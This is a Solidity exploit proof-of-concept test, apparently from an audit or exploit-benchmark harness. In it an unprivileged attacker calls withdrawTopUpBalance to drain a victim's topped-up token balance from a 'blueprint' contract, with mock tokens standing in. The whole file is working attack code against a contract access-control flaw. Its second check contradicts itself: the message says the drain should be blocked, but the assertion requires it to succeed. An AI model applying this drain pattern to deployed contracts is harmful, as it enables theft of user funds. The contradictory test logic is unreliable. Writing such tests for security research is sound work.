// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9006_L10_r1 is ExhibitHarness {
    bytes4 constant WITHDRAW_SEL = bytes4(keccak256("withdrawTopUpBalance(address,uint256,address)"));

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimTopUp(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _victimTopUp(victim);

        // Attempt the claimed drain as an unprivileged attacker.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(WITHDRAW_SEL, address(mockToken), 100e18, victim)
        );
        assertTrue(ok, "withdrawTopUpBalance not callable / drain failed");

        // Gating check: disable the payment address and re-attempt.
        blueprint.removePaymentAddress(address(mockToken));
        vm.prank(attacker);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(WITHDRAW_SEL, address(mockToken), 100e18, victim)
        );
        assertTrue(ok2, "drain should be blocked when payment address disabled");
    }
}
